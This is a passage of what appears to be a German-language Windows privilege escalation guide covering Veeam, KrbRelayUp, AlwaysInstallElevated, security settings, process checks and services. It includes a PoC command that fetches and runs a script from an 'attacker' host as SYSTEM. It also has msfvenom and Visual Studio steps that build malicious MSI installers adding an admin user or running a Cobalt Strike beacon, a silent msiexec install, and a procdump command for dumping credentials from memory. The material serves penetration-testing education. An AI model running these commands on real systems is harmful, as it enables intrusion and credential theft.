- **Behobene Mindestversionen**: Veeam nennt **11a Build 11.0.1.1261 P20230227** und **12 Build 12.0.0.1420 P20230223** als erste behobene Versionen; frühere Versionen sind betroffen. Anhand einer vierteiligen Dateiversion allein lässt sich bei diesen Buildnummern nicht zwischen einem ungepatchten Basis-Build und einem späteren Patch unterscheiden. Prüfen Sie die Patchkennung anhand der [Build-Historie des Anbieters](https://www.veeam.com/kb2680), bevor Sie einen Build an der Versionsgrenze als behoben einstufen.
- **Exploit**: Legen Sie ein PoC wie `VeeamHax.exe` zusammen mit den erforderlichen Veeam-DLLs im selben Verzeichnis ab und lösen Sie dann über den lokalen Socket eine SYSTEM-Payload aus:

```powershell
.\VeeamHax.exe --cmd "powershell -ep bypass -c \"iex(iwr http://attacker/shell.ps1 -usebasicparsing)\""
```

Der Dienst führt den Befehl als SYSTEM aus.

Das zitierte PoC demonstriert die Befehlsausführung als SYSTEM, sofern die zusätzlichen Voraussetzungen erfüllt sind; der Sicherheitshinweis des Anbieters beschreibt das Problem der Offenlegung von Anmeldedaten.

## KrbRelayUp

Die ursprüngliche Beschreibung der Standardumgebung lautete:

Eine **lokale Rechteausweitung** ist in Windows-**Domänen** umgebungen unter bestimmten Bedingungen möglich. Zu diesen Bedingungen zählen Umgebungen, in denen **LDAP-Signierung nicht erzwungen wird,** Benutzer über Eigenrechte verfügen, die es ihnen ermöglichen, **ressourcenbasierte eingeschränkte Delegierung (RBCD)** zu konfigurieren, und Benutzer Computer in der Domäne erstellen können. Wichtig ist, dass diese **Voraussetzungen** bei Verwendung der **Standardeinstellungen** erfüllt sind.

Ein lokales Kerberos-Relay kann von einer Anmeldung mit geringeren Rechten zu einem privilegierten Schreibzugriff auf das Verzeichnis führen, wenn sich ein geeigneter COM-Server authentifiziert und die weitergeleitete Identität über Rechte am Zielobjekt verfügt. [Die KrbRelay-Dokumentation](https://github.com/cube0x0/KrbRelay) beschreibt sowohl RBCD- als auch LDAP-Schreibzugriffe auf `msDS-KeyCredentialLink` (Shadow Credentials); KrbRelayUp automatisiert einige dieser Pfade. Eine RBCD-Kette setzt geeignete Delegierungs- und Zielobjektrechte voraus, während eine Shadow-Credential-Kette Schreibrechte für Schlüsselanmeldedaten und einen KDC voraussetzt, der den Zertifikatsauthentifizierungspfad unterstützt. Keiner der beiden Pfade ergibt sich allein aus der Mitgliedschaft in der Domäne.

Prüfen Sie die Richtlinien des tatsächlichen DC für [LDAP-Signierung](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-signing) und [LDAPS-Kanalbindung](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding), die Objekt-ACL der weitergeleiteten Identität sowie die Authentifizierungs- und Identitätswechselebenen der ausgewählten COM-Klasse. Der Anmeldetyp und der Anmeldeinformationskontext des Aufrufers sind wichtig: Eine WinRM-Sitzung kann sich anders verhalten als eine interaktive Anmeldung oder eine Anmeldung mit neuen Anmeldeinformationen. Auch Firewall-/OXID-Routing und installierte Updates können das Ergebnis beeinflussen. Betrachten Sie eine permissive Richtlinie oder eine passende ACL als Prüfungsanlass; eine passive Enumeration sollte weder COM-Zwangsaufrufe noch Relay-Authentifizierung oder Verzeichnisänderungen auslösen. Ein Shadow-Credential für ein Computerkonto kann zu einem Maschinenticket führen und – nur wenn dieses Konto über die erforderlichen Rechte zur Verzeichnisreplikation verfügt – zu einem separaten DCSync-Pfad.

Finden Sie den **Exploit in** [**https://github.com/Dec0ne/KrbRelayUp**](https://github.com/Dec0ne/KrbRelayUp)

Weitere Informationen zum Ablauf des Angriffs finden Sie unter [https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/)<sup>[[36]](#references)</sup>

## AlwaysInstallElevated

**Wenn** diese beiden Registrierungseinträge **aktiviert** sind (Wert ist **0x1**), können Benutzer beliebiger Berechtigungsstufen **installieren** (ausführen), und zwar `*.msi`-Dateien als NT AUTHORITY\\**SYSTEM**.

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### Metasploit-Payloads

```bash
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi-nouac -o alwe.msi #No uac format
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi -o alwe.msi #Using the msiexec the uac won't be prompted
```

Wenn Sie über eine Meterpreter-Sitzung verfügen, können Sie diese Technik mit dem Modul **`exploit/windows/local/always_install_elevated`** automatisieren.

### PowerUP

Verwenden Sie den Befehl `Write-UserAddMSI` aus PowerUp, um im aktuellen Verzeichnis eine Windows-MSI-Datei zur Rechteausweitung zu erstellen. Dieses Skript schreibt ein vorkompiliertes MSI-Installationsprogramm, das zum Hinzufügen eines Benutzers/einer Gruppe auffordert (Sie benötigen also Zugriff über die grafische Oberfläche):

```
Write-UserAddMSI
```

Führen Sie einfach die erstellte Binärdatei aus, um Ihre Berechtigungen auszuweiten.

### MSI-Wrapper

Lesen Sie dieses Tutorial, um zu erfahren, wie Sie mit diesem Tool einen MSI-Wrapper erstellen. Beachten Sie, dass Sie eine „**.bat**“-Datei einbinden können, wenn Sie **nur** **Befehlszeilen** **ausführen** möchten.


{{#ref}}
msi-wrapper.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-wix"></span>MSI mit WiX erstellen


{{#ref}}
create-msi-with-wix.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-visual-studio"></span>MSI mit Visual Studio erstellen

- **Erstellen Sie** mit Cobalt Strike oder Metasploit eine **neue Windows-EXE-TCP-Payload** unter `C:\privesc\beacon.exe`
- Öffnen Sie **Visual Studio**, wählen Sie **Neues Projekt erstellen** aus und geben Sie „installer“ in das Suchfeld ein. Wählen Sie das Projekt **Setup-Assistent** aus und klicken Sie auf **Weiter**.
- Geben Sie dem Projekt einen Namen, zum Beispiel **AlwaysPrivesc**, verwenden Sie **`C:\privesc`** als Speicherort, wählen Sie **Lösung und Projekt im selben Verzeichnis ablegen** aus und klicken Sie auf **Erstellen**.
- Klicken Sie so lange auf **Weiter** , bis Sie Schritt 3 von 4 erreichen (Dateien zum Einfügen auswählen). Klicken Sie auf **Hinzufügen** und wählen Sie die soeben erstellte Beacon-Payload aus. Klicken Sie anschließend auf **Fertigstellen**.
- Markieren Sie das Projekt **AlwaysPrivesc** im **Projektmappen-Explorer** und ändern Sie in den **Eigenschaften** **TargetPlatform** von **x86** zu **x64**.
  - Es gibt weitere Eigenschaften, die Sie ändern können, etwa **Autor** und **Hersteller** , wodurch die installierte App legitimer wirken kann.
- Klicken Sie mit der rechten Maustaste auf das Projekt und wählen Sie **Ansicht > Benutzerdefinierte Aktionen**.
- Klicken Sie mit der rechten Maustaste auf **Installieren** und wählen Sie **Benutzerdefinierte Aktion hinzufügen**.
- Doppelklicken Sie auf **Anwendungsordner**, wählen Sie Ihre Datei **beacon.exe** aus und klicken Sie auf **OK**. Dadurch wird sichergestellt, dass die Beacon-Nutzlast ausgeführt wird, sobald das Installationsprogramm gestartet wird.
- Ändern Sie unter **Eigenschaften der benutzerdefinierten Aktion** den Wert von **Run64Bit** in **True**.
- Erstellen Sie es schließlich **mit „Build“**.
  - Wenn die Warnung `File 'beacon-tcp.exe' targeting 'x64' is not compatible with the project's target platform 'x86'` angezeigt wird, stellen Sie sicher, dass als Plattform x64 festgelegt ist.

### MSI-Installation

So führen Sie die **Installation** der schädlichen `.msi`-Datei im **Hintergrund** aus:

```
msiexec /quiet /qn /i C:\Users\Steve.INFERNO\Downloads\alwe.msi
```

Um diese Sicherheitslücke auszunutzen, können Sie Folgendes verwenden: _exploit/windows/local/always_install_elevated_

## <span class="translation-source-anchor" id="antivirus-and-detectors"></span>Antivirus und Erkennungstools

### <span class="translation-source-anchor" id="audit-settings"></span>Überwachungseinstellungen

Diese Einstellungen legen fest, was **protokolliert** wird. Sie sollten ihnen daher besondere Aufmerksamkeit schenken.

```
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit
```

### WEF

Bei Windows Event Forwarding ist es interessant zu wissen, wohin die Protokolle gesendet werden.

```bash
reg query HKLM\Software\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager
```

### LAPS

**LAPS** dient der **Verwaltung lokaler Administratorkennwörter** und stellt sicher, dass jedes Kennwort auf in eine Domäne eingebundenen Computern **eindeutig und zufällig generiert ist sowie regelmäßig aktualisiert wird** . Diese Kennwörter werden sicher in Active Directory gespeichert und sind nur für Benutzer zugänglich, denen über ACLs ausreichende Berechtigungen erteilt wurden. Diese können dadurch autorisiert auf lokale Administratorkennwörter zugreifen.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

### WDigest

Wenn WDigest aktiv ist, werden **Kennwörter im Klartext in LSASS gespeichert** (Local Security Authority Subsystem Service).\
[**Weitere Informationen zu WDigest auf dieser Seite**](../stealing-credentials/credentials-protections.md#wdigest).

```bash
reg query 'HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' /v UseLogonCredential
```

### <span class="translation-source-anchor" id="lsa-protection"></span>LSA-Schutz

Ab **Windows 8.1** führte Microsoft einen verbesserten Schutz für die Local Security Authority (LSA) ein, um Versuche nicht vertrauenswürdiger Prozesse zu **blockieren** , **ihren Speicher auszulesen** oder Code einzuschleusen und so das System zusätzlich zu schützen.\
[**Weitere Informationen zum LSA-Schutz finden Sie hier**](../stealing-credentials/credentials-protections.md#lsa-protection).

```bash
reg query 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\LSA' /v RunAsPPL
```

### <span class="translation-source-anchor" id="credentials-guard"></span>Anmeldedatenschutz

**Credential Guard** wurde in **Windows 10** eingeführt. Es soll auf einem Gerät gespeicherte Anmeldedaten vor Bedrohungen wie Pass-the-Hash-Angriffen schützen. [**Weitere Informationen zu Credential Guard finden Sie hier.**](../stealing-credentials/credentials-protections.md#credential-guard)

```bash
reg query 'HKLM\System\CurrentControlSet\Control\LSA' /v LsaCfgFlags
```

### <span class="translation-source-anchor" id="cached-credentials"></span>Zwischengespeicherte Anmeldedaten

**Domänenanmeldedaten** werden von der **Local Security Authority** (LSA) authentifiziert und von Betriebssystemkomponenten verwendet. Wenn die Anmeldedaten eines Benutzers von einem registrierten Sicherheitspaket authentifiziert werden, werden in der Regel Domänenanmeldedaten für diesen Benutzer eingerichtet.\
[**Weitere Informationen zu zwischengespeicherten Anmeldedaten finden Sie hier**](../stealing-credentials/credentials-protections.md#cached-credentials).

```bash
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\MICROSOFT\WINDOWS NT\CURRENTVERSION\WINLOGON" /v CACHEDLOGONSCOUNT
```

## <span class="translation-source-anchor" id="users--groups"></span>Benutzer & Gruppen

### <span class="translation-source-anchor" id="enumerate-users--groups"></span>Benutzer und Gruppen auflisten

Prüfen Sie, ob Gruppen, denen Sie angehören, über interessante Berechtigungen verfügen.

```bash
# CMD
net users %username% #Me
net users #All local users
net localgroup #Groups
net localgroup Administrators #Who is inside Administrators group
whoami /all #Check the privileges

# PS
Get-WmiObject -Class Win32_UserAccount
Get-LocalUser | ft Name,Enabled,LastLogon
Get-ChildItem C:\Users -Force | select Name
Get-LocalGroupMember Administrators | ft Name, PrincipalSource
```

### <span class="translation-source-anchor" id="privileged-groups"></span>Gruppen mit erhöhten Rechten

Wenn Sie **einer Gruppe mit erhöhten Rechten angehören, können Sie möglicherweise Ihre Berechtigungen erweitern**. Hier erfahren Sie mehr über Gruppen mit erhöhten Rechten und wie Sie diese missbrauchen können, um Ihre Berechtigungen zu erweitern:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### Token-Manipulation

**Erfahren Sie mehr** darüber, was ein **Token** ist, auf dieser Seite: [**Windows-Tokens**](../authentication-credentials-uac-and-efs/index.html#access-tokens).\
Auf der folgenden Seite erfahren Sie mehr über **interessante Tokens** und wie Sie diese missbrauchen können:


{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="logged-users--sessions"></span>Angemeldete Benutzer / Sitzungen

```bash
qwinsta
klist sessions
```

### <span class="translation-source-anchor" id="home-folders"></span>Basisordner

```bash
dir C:\Users
Get-ChildItem C:\Users
```

### <span class="translation-source-anchor" id="password-policy"></span>Kennwortrichtlinie

```bash
net accounts
```

### <span class="translation-source-anchor" id="get-the-content-of-the-clipboard"></span>Inhalt der Zwischenablage abrufen

```bash
powershell -command "Get-Clipboard"
```

## <span class="translation-source-anchor" id="running-processes"></span>Laufende Prozesse

### <span class="translation-source-anchor" id="file-and-folder-permissions"></span>Datei- und Ordnerberechtigungen

Listen Sie zunächst die Prozesse auf und **prüfen Sie, ob sich Kennwörter in der Befehlszeile des Prozesses befinden**.\
Prüfen Sie, ob Sie **eine laufende Binärdatei überschreiben können** oder Schreibberechtigungen für den Ordner der Binärdatei haben, um mögliche [**DLL-Hijacking-Angriffe**](dll-hijacking/index.html) auszunutzen:

```bash
Tasklist /SVC #List processes running and services
tasklist /v /fi "username eq system" #Filter "system" processes

#With allowed Usernames
Get-WmiObject -Query "Select * from Win32_Process" | where {$_.Name -notlike "svchost*"} | Select Name, Handle, @{Label="Owner";Expression={$_.GetOwner().User}} | ft -AutoSize

#Without usernames
Get-Process | where {$_.ProcessName -notlike "svchost*"} | ft ProcessName, Id
```

Prüfen Sie immer, ob [**Electron-/CEF-/Chromium-Debugger** ausgeführt werden. Sie könnten diese missbrauchen, um Ihre Berechtigungen zu erweitern](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

Ein Debugger-Listener kann nur kurzzeitig aktiv sein. Daher beweist sein Fehlen in einer einzelnen passiven Portaufnahme nicht, dass er nie erreichbar war. Setzen Sie jeden beobachteten Listener mit seiner PID, dem Prozesseigentümer und der Möglichkeit des Benutzers mit geringeren Rechten, ihn zu erreichen, in Beziehung. Ein Anwendungsname oder Debug-Flag allein belegt keine Codeausführung über Benutzergrenzen hinweg. Führen Sie routinemäßige Aufzählungen passiv durch, statt Debugger-Befehle zu senden.

**Berechtigungen der Prozessdateien überprüfen**

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v "system32"^|find ":"') do (
	for /f eol^=^"^ delims^=^" %%z in ('echo %%x') do (
		icacls "%%z"
2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo.
	)
)
```

**Berechtigungen der Ordner der Prozessbinärdateien prüfen (**[**DLL-Hijacking**](dll-hijacking/index.html))

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v
"system32"^|find ":"') do for /f eol^=^"^ delims^=^" %%y in ('echo %%x') do (
	icacls "%%~dpy\" 2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users
todos %username%" && echo.
)
```

### <span class="translation-source-anchor" id="snort-dynamic-preprocessor-directories"></span>Verzeichnisse für dynamische Snort-Präprozessoren

Snort 2 kann freigegebene Bibliotheken aus einem `dynamicpreprocessor directory` laden, das in der mit `snort.exe -c <config>` ausgewählten Konfiguration deklariert ist. Bei einer geplanten Aufgabe oder einem Dienst, der Snort unter einem anderen Konto ausführt, überprüfen Sie genau diese Konfiguration und die ACL des deklarierten Modulverzeichnisses. Wenn Ihr Token dort Dateien erstellen kann, ist der Pfad ein Kandidat für eine Überprüfung auf Codeausführung, wenn diese Aufgabe oder dieser Dienst das nächste Mal Module lädt. Überprüfen Sie die effektiven Berechtigungen des Ausführungskontos, die aktive Konfiguration, die Modulkompatibilität sowie etwaige Einschränkungen durch Verweigerungen oder Freigaben; ein beschreibbares Verzeichnis allein belegt keine Rechteausweitung. [Die Dokumentation zu Snorts dynamischen Präprozessoren](https://www.snort.org/documents/dpx-readme) beschreibt das Laden von Modulen zur Laufzeit.

### <span class="translation-source-anchor" id="privileged-web-service-with-a-writable-document-root"></span>Privilegierter Webdienst mit beschreibbarem Dokumentstammverzeichnis

Vergleichen Sie bei einer Windows-Installation von Apache den ausführbaren Pfad und das Ausführungskonto des Dienstes mit dem `DocumentRoot` in der aktiven `httpd.conf`. Überprüfen Sie bei einem herkömmlichen XAMPP-Layout `C:\xampp\apache\conf\httpd.conf` und die ACL des konfigurierten Dokumentstammverzeichnisses, häufig `C:\xampp\htdocs`. Wenn ein Benutzer mit geringeren Berechtigungen in diesem Stammverzeichnis Dateien erstellen kann, während Apache als `LocalSystem` ausgeführt wird, kann die serverseitige Codeausführung die Berechtigungsgrenze des Hosts überschreiten. Stellen Sie sicher, dass der Dienst ausgeführt wird, der genaue Pfad bereitgestellt wird und ein serverseitiger Handler den Dateityp verarbeitet; ein beschreibbares Stammverzeichnis belegt für sich genommen nur die Möglichkeit, Dateien anzulegen. Überprüfen Sie die ACLs, ohne eine Testdatei zu schreiben:

```powershell
Get-CimInstance Win32_Service -Filter "Name='Apache2.4'" | Select-Object Name, State, StartName, PathName
Select-String -Path 'C:\xampp\apache\conf\httpd.conf' -Pattern '^\s*DocumentRoot\s+'
icacls 'C:\xampp\htdocs'
```

Bei einer herkömmlichen WAMP-Installation verweist der Dienst möglicherweise auf eine versionierte Datei `C:\wamp64\bin\apache\apache*\bin\httpd.exe` (oder `C:\wamp\...` bei einem 32-Bit-Layout), deren Konfiguration sich daneben unter `conf\httpd.conf` befindet, und verwendet als Stammverzeichnis standardmäßig `C:\wamp64\www` oder `C:\wamp\www`. Überprüfen Sie gemeinsam das genaue Dienstabbild, seine Ausführungsidentität, das effektive `DocumentRoot` (einschließlich der Auflösung von `${INSTALL_DIR}` und der Virtual-Host-Überschreibungen) sowie die ACL des Stammverzeichnisses. Ein beschreibbares WAMP-Verzeichnis belegt weder, dass Apache als `SYSTEM` ausgeführt wird, noch, dass die übermittelte Datei ausgeführt wird. [Apache erläutert, wie ein Windows-Dienst seine Konfiguration auswählt](https://httpd.apache.org/docs/2.4/platform/windows.html#winnt-service).

### <span class="translation-source-anchor" id="writable-iis-root-and-application-pool-network-identity"></span>Beschreibbares IIS-Stammverzeichnis und Netzwerkidentität des Anwendungspools

Ordnen Sie bei IIS ein beschreibbares physisches Verzeichnis einer **aktiven Site/Anwendung** in `applicationHost.config` zu und ermitteln Sie anschließend den konfigurierten Pool und den serverseitigen Handler. In einem bereitgestellten Verzeichnis abgelegter Code wird nur dann als Pool ausgeführt, wenn IIS diesen Dateityp verarbeitet und die Route erreichbar ist. Prüfen Sie den effektiven Dateierstellungszugriff des aktuellen Benutzers, den Laufzeitstatus der Site, den Handler und pfadspezifische Überschreibungen, bevor Sie ein beschreibbares Verzeichnis als Möglichkeit zur Codeausführung einstufen.

Die dynamische ASP.NET-Kompilierung bietet einen separaten Prüfpfad: generierte Dateien im Kompilierungsverzeichnis der Anwendung. Standardmäßig ist dies ein `Temporary ASP.NET Files`-Verzeichnis unter der betreffenden .NET-Framework-Installation; die Anwendung kann den Pfad jedoch mit `<compilation tempDirectory>` ändern. [Microsoft dokumentiert den Speicherort und die Unterverzeichnisse pro Anwendung](https://learn.microsoft.com/en-us/previous-versions/aspnet/ms366723%28v%3Dvs.100%29) und [empfiehlt, Kompilierungsverzeichnisse zu isolieren, wenn Anwendungspools einander nicht vertrauen](https://learn.microsoft.com/en-us/iis/manage/creating-websites/provisioning-iis-7-sites-for-shared-hosting#configuring-aspnet-temporary-compilation-directories). Wenn ein Token mit geringeren Berechtigungen generierten Quellcode im Cache der **betreffenden** Anwendung ändern kann, prüfen Sie, ob diese Anwendung ihn unter einer Identität des [Workerprozesses](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities) mit höheren Berechtigungen neu kompiliert. Eine Datei- oder Verzeichnis-ACL allein beweist keine Codeausführung: Setzen Sie den Cache mit der aktiven Anwendung, dem effektiven Token und der ACL, den Kompilierungseinstellungen, der Prozessidentität und dem Zeitpunkt einer Neukompilierung in Beziehung. Verwenden Sie eine schreibgeschützte Metadatenprüfung; lösen Sie während der Bestandsaufnahme keine Kompilierung aus und ändern Sie keine Cache-Dateien.

Ein IIS-Pool, der als `ApplicationPoolIdentity` oder `NetworkService` konfiguriert ist, authentifiziert sich bei Domänenressourcen üblicherweise als **Computerkonto des Hosts**, obwohl sein lokales Token möglicherweise nur geringe Berechtigungen hat. `LocalSystem` verfügt lokal bereits über weitreichende Berechtigungen und verwendet im Netzwerk ebenfalls das Computerkonto; `LocalService` übermittelt normalerweise anonyme Netzwerk-Anmeldeinformationen. Ein `SpecificUser`-Pool verwendet stattdessen das dafür konfigurierte Konto. [Microsoft dokumentiert diese Identitätstypen](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/applicationpools/add/processmodel) und die [Netzwerkidentität des Anwendungspools](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). Eine nicht angegebene Identitätseinstellung kann die Standardwerte des Pools übernehmen, die sich je nach IIS-Generation unterscheiden. Ermitteln Sie daher die effektive Konfiguration, statt anhand des Poolnamens zu raten. Wenn Codeausführung einen Pool mit einer Netzwerkidentität des Computerkontos erreicht, prüfen Sie die Verzeichnisberechtigungen genau dieses **Computers** . Für [DCSync](../active-directory-methodology/dcsync.md) sind Replikationsrechte auf dem Domänennamenskontext erforderlich; ein Ticket für ein Computerkonto oder die Rolle des Hosts allein belegt diese Rechte nicht. Bei einer passiven Bestandsaufnahme sollten Sie Konfiguration und ACLs prüfen, ohne eine Datei hochzuladen, eine Netzwerkauthentifizierung auszulösen oder Tickets anzufordern.

Verfolgen Sie bei einem lesbaren ASP.NET-Handler, der einen Hilfsprozess startet, jeden aus einer Anforderung stammenden Wert durch Authentifizierung, Entschlüsselung, Validierung und Befehlserstellung. Ein Handler, der ein dekodiertes Token in `ProcessStartInfo("cmd", "/c ...")` verkettet, kann es Shell-Metazeichen ermöglichen, den Befehl zu ändern; [Microsoft dokumentiert die Sonderzeichen von `cmd`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd). Stellen Sie fest, dass ein nicht vertrauenswürdiger Aufrufer den dekodierten Wert tatsächlich beeinflussen und den Handler erreichen kann. Ermitteln Sie anschließend die effektive Identität des Anwendungspools oder des impersonierten Benutzers sowie die Identität des untergeordneten Prozesses. Eine lesbare Quellcodezeile, ein Listener auf localhost oder eine Schwachstelle im Tokenformat allein beweist keine Ausführung von Befehlen mit erhöhten Berechtigungen. Prüfen Sie Quellcode und Poolkonfiguration, ohne bei einer passiven Bestandsaufnahme gefälschte Anforderungen zu senden oder den Hilfsprozess auszuführen.

Bei einem PHP-Dienst unter Windows kann ein durch eine Anforderung gesteuerter Pfad, der an [`include` oder `require`](https://www.php.net/manual/en/function.include.php) übergeben wird, eine PHP-Datei auswerten, die ein Benutzer mit geringeren Berechtigungen beschreiben kann, und zwar unter der Identität des Workerprozesses. Bestätigen Sie, dass die Anforderung diese Anweisung erreichen kann, der aufgelöste Pfad auf eine Datei verweist, die der Benutzer mit geringeren Berechtigungen ändern und der Worker lesen kann, geltende PHP-Pfadbeschränkungen das Einbinden zulassen und der Worker tatsächlich mit höheren Berechtigungen ausgeführt wird. Ein Loopback-Listener oder eine beschreibbare Datei allein weist diese Angriffskette nicht nach. Prüfen Sie Quellcode, Dienstidentität und Datei-ACLs, ohne den Endpunkt während einer passiven Bestandsaufnahme aufzurufen.

### <span class="translation-source-anchor" id="memory-password-mining"></span>Passwortsuche im Speicher

Mit **procdump** aus den Sysinternals-Tools können Sie einen Speicherauszug eines laufenden Prozesses erstellen. Bei Diensten wie FTP befinden sich die **Anmeldeinformationen im Klartext im Speicher**. Versuchen Sie, den Speicher auszulesen und die Anmeldeinformationen zu finden.

```bash
procdump.exe -accepteula -ma <proc_name_tasklist>
```

### <span class="translation-source-anchor" id="insecure-gui-apps"></span>Unsichere GUI-Anwendungen

**Anwendungen, die als SYSTEM ausgeführt werden, ermöglichen es einem Benutzer möglicherweise, eine CMD-Shell zu starten oder Verzeichnisse zu durchsuchen.**

Beispiel: „Windows-Hilfe und Support“ (Windows + F1), nach „Eingabeaufforderung“ suchen, auf „Klicken, um die Eingabeaufforderung zu öffnen“ klicken

### <span class="translation-source-anchor" id="privileged-project-file-import"></span>Import von Projektdateien mit erhöhten Rechten

Eine Anwendung, die Projekte automatisch aus einem beschreibbaren Drop-Verzeichnis eines Benutzers mit niedrigeren Rechten öffnet, überschreitet beim Import unter dem Konto des Importers eine Eingabevertrauensgrenze. Prüfen Sie den **genauen beschreibbaren Pfad**, den Prozess oder Task, der ihn öffnet, dessen effektive Identität und den Parser-Build. Ein [historisches Problem beim Öffnen/Wiederherstellen von Ghidra-Projekten](https://github.com/NationalSecurityAgency/ghidra/issues/71) ermöglichte XML-externe Entitäten in Projektmetadaten; eine Netzwerkentität konnte unter Windows eine Authentifizierung über das Importerkonto auslösen, wenn die [Richtlinien für ausgehendes SMB und NTLM](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-ntlm-blocking) dies zulassen. Dies ist ein Hinweis auf eine mögliche Offenlegung von Zugangsdaten, kein unmittelbarer Administratorzugriff: Die Reaktion muss über einen separaten autorisierten oder verwundbaren Pfad nutzbar sein, und aktuelle Builds müssen anhand ihres tatsächlichen Patchstands bewertet werden. Öffnen Sie während der passiven Erkundung kein manipuliertes Projekt; prüfen Sie den Importablauf und die ACLs.

## <span class="translation-source-anchor" id="services"></span>Dienste

Das Recht [`SC_MANAGER_CREATE_SERVICE`](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) für das Service Control Manager (SCM)-Objekt ist von den Rechten für einen bestehenden Dienst getrennt. Eine erfolgreiche schreibgeschützte [Zugriffsanforderung für `OpenSCManager`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-openscmanagerw) auf dieses Recht ist ein Prüfhinweis, kein Beleg dafür, dass ein neuer Dienst ausgeführt werden kann. [`CreateService` gibt ein Handle zurück](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicew), dessen Dienstzugriffsrechte bei der Erstellung angefordert werden; Beim späteren erneuten Öffnen des Dienstes erfolgt eine separate Zugriffsprüfung, die fehlschlagen kann, auch wenn das ursprüngliche Handle verwendet werden konnte. Prüfen Sie separat das effektive lokale oder Remote-Token, die gewährten Handle-Rechte, das Dienstkonto, die Startregelung und den ausführbaren Pfad. Erstellen oder starten Sie während der passiven Erkundung keinen Dienst.

Bei einem Remote-Pfad zur Dienstinstallation müssen Sie diese SCM-Rechte mit einer Freigabe auf dem Zielsystem abgleichen, in die dieselbe **Netzwerkanmeldung** schreiben kann, sowie mit deren zugrunde liegender NTFS-ACL und einem lokalen ausführbaren Pfad, den das Dienstkonto ausführen kann. Ein Konto ohne Administratorrechte kann diese Grenze überschreiten, wenn sowohl ungewöhnlich weitreichende SCM-Rechte als auch ein Pfad zur Dateiablage vorhanden sind; eine administrative Freigabe ist keine zwingende Voraussetzung. Schreibzugriff auf eine Freigabe allein oder ein Hinweis auf das Erstellen eines Dienstes über SCM allein belegt nicht, dass der neue Dienst unter einer höher privilegierten Identität gestartet werden kann.

Ein bestehender Dienst kann beim Start, beim Herunterfahren oder bei einem anderen Lebenszyklusereignis eine Hilfsprogrammdatei aufrufen, selbst wenn diese in seinem `ImagePath` nicht vorhanden ist. Wird der Name des Hilfsprogramms in ein Verzeichnis aufgelöst, in das ein Benutzer mit niedrigeren Rechten schreiben kann, und läuft der Dienst unter einer höher privilegierten Identität, ist eine fehlende Hilfsprogrammdatei ein möglicher Kandidat für einen bedingten Austausch. Bestätigen Sie den **tatsächlichen Dienstcode oder den dokumentierten Aufruf des Hilfsprogramms**, den aufgelösten ausführbaren Pfad und die Suchreihenfolge, die Rechte zum Erstellen von Verzeichnissen, die Dienstidentität sowie einen verfügbaren Lebenszyklusauslöser. Ein beschreibbares Dienstverzeichnis oder eine fehlende Datei allein belegt nicht, dass der Dienst die Datei lädt; bei einer passiven Prüfung sollte der Dienst weder gestartet noch angehalten werden.

Für einen bestehenden Dienst erlaubt [`SERVICE_START` das Übergeben von Argumenten an `StartService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-startservicew); dies ist von [`SERVICE_CHANGE_CONFIG`](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) zu unterscheiden. Prüfen Sie den Code des Dienstes oder seine dokumentierte Schnittstelle, bevor Sie das Startrecht als mehr als ein Steuerungsrecht einstufen. Verwendet der Dienst ein vom Aufrufer gewähltes Argument als Protokoll- oder Exportpfad, prüfen Sie die Dienstidentität, den genauen Ablauf vom Argument bis zum Schreibvorgang, die Pfadbeschränkungen und die Berechtigungen der **erstellten Datei**. Ein Schreibvorgang in ein geschütztes Verzeichnis kann nur dann zur Rechteausweitung führen, wenn ein separater privilegierter Prozess oder Loader diese Datei verwendet; ein beschreibbares Protokoll oder ein Startrecht allein reicht nicht aus. Bei einer passiven Bestandsaufnahme sollte der Dienst weder gestartet noch eine Testdatei erstellt werden.

